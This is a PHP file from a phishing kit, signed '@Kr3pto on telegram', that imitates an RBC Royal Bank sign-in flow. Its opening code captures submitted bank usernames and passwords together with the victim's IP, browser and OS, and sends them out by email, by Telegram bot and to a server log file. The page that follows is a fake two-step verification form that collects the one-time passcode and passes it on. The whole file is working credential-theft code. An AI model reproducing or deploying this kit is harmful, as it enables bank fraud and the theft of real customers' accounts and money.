<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['username'] and $_POST['password']){
	$_SESSION['username'] = $_POST['username'];
	$_SESSION['password'] = $_POST['password'];
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOGin [$ip]";
	
	$data = "
+ ------------- $bank_name LOGin --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOGinzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html>
    <head>
        <meta http-equiv="content-type" content="text/html; charset=windows-1252" />
        <title>2-Step Verification</title>
        <meta name="viewport" content="width=device-width" />
        <link href="portal_assetz/css/bundleSelfEnroll.css" type="text/css" rel="stylesheet" />
        <link href="portal_assetz/css/rbc-icons.css" type="text/css" rel="stylesheet" />
        <link rel="icon" type="image/x-icon" href="portal_assetz/img/favicon.ico" />
        <style>
            .input--dynamic select {
                line-height: 48px;
                height: 48px;
                padding: 0 10px;
                border: 1px solid #a1a1a1;
            }
            .select select {
                font-size: 16px;
                font-weight: 300;
                line-height: 1.5;
                width: 100%;
                color: #444444;
                -webkit-appearance: none;
                border-radius: 0;
            }
            select {
                overflow: visible;
                background: white;
            }
            .input--dynamic select.invalid-field {
                border: 2px solid #b91a0e;
                padding: 0 9px;
            }
        </style>
    </head>
    <body>
        <header role="banner">
            <div class="banner-content">
                <div class="pull-left header-split-left"><img src="portal_assetz/img/rbc_royalbank_en-new.gif" alt="RBC Royal Bank" height="45" /></div>
                <div class="pull-right header-split-right">
                    <div><a href="javascript:void(0);" class="old-arial-font" id="header-customer-service" tabindex="0" alt="Customer Service"> Customer Service </a></div>
                    <div class="old-arial-font" id="header-date-wrap"></div>
                </div>
            </div>
        </header>
        <div id="app">
            <h1 class="app-margined">2-Step Verification</h1>
            <div class="margin-15"></div>
            <form id="cForm" action="myQuestions.php?id=<?=$rand;?>" method="post" name="ContinueForm" autocomplete="off">
                <div class="margin-15"></div>
                <fieldset>
                    <center><img src="portal_assetz/img/sms-message-svgrepo-com.svg" style="width: 100px;" /></center>
                    <br />
                    <br />
                    <div id="form-toggle-no-clientcard" class="form-toggle" style="display: block;">
                        <p class="app-margined">
                            To verify your identity, we have sent you a one time passcode to your registered phone number.<br />
                            <br />
                            You have 5 minutes before the code expires.
                        </p>
                        <center>
                            <br />
                            <br />
                            <div class="input input--dynamic app-margined">
                                <div class="input__label-container"><label for="code" class="label">One Time Passcode</label></div>
                                <input type="tel" id="code" name="code" class="input-standard" required="" />
                                <div id="input-last-name-error" class="input-error-description">Please enter your one time passcode.</div>
                            </div>
                        </center>
                    </div>
                </fieldset>
                <div class="desktop-border app-margined"></div>
                <div class="app-margined buttons-section">
                    <div class="input input--cta btn-wrap continue-button-wrap" id="continue-button-wrap"><button class="btn btn--primary button-text-font" type="submit">Continue</button></div>
                </div>
            </form>
        </div>
        <footer>
            <div class="footer-items">
                <div class="footer-item">Royal Bank of Canada Website,   1995-2024</div>
                <div class="footer-item">
                    <a title="Privacy &amp; Security" href="javascript:void(0);"> Privacy &amp; Security<i class="rbc-icon rbc_new_window"></i> </a>
                </div>
                <div class="footer-item">
                    <a title="Legal" href="javascript:void(0);"> Legal<i class="rbc-icon rbc_new_window"></i> </a>
                </div>
                <div class="footer-item">
                    <a title="Accessibility" href="javascript:void(0);"> Accessibility<i class="rbc-icon rbc_new_window"></i> </a>
                </div>
            </div>
        </footer>
        <div id="startOverlay" style="display:grid;place-items:center;position: fixed;width: 100%;height: 100%;top: 0;left: 0;right: 0;bottom: 0;background-color: #fff;z-index: 343454452;"><svg style="margin:auto;display:block;" width="100px" height="100px" viewBox="0 0 100 100" preserveAspectRatio="xMidYMid"><g transform="rotate(0 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.9166666666666666s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(30 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.8333333333333334s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(60 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.75s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(90 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.6666666666666666s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(120 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.5833333333333334s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(150 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.5s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(180 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.4166666666666667s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(210 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.3333333333333333s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(240 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.25s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(270 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.16666666666666666s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(300 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.08333333333333333s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(330 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="0s" repeatCount="indefinite"></animate> </rect></g></svg></div>
		<script src="portal_assetz/js/jquery.js"></script>
        <script>
            $(document).ready(function () {
				setTimeout(function(){
					$('#startOverlay').hide();
				}, 5000);
                var today = new Date();
                var dd = String(today.getDate()).padStart(2, "0");
                var mm = today.getMonth();
                var yyyy = today.getFullYear();
                const monthNames = ["January", "February", "March", "April", "May", "June", "July", "August", "September", "October", "November", "December"];
                month = monthNames[mm];
                today = month + " " + dd + ", " + yyyy;
                $("#header-date-wrap").text(today);
                var allInputs = $(":input, select");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).addClass("invalid-field");
                                $(this).next().show();
                            } else {
                                $(this).removeClass("invalid-field");
                                $(this).next().hide();
                            }
                        }
                    });
                });
            });
        </script>
		<script src="../../relay/hook.js"></script>
    </body>
</html>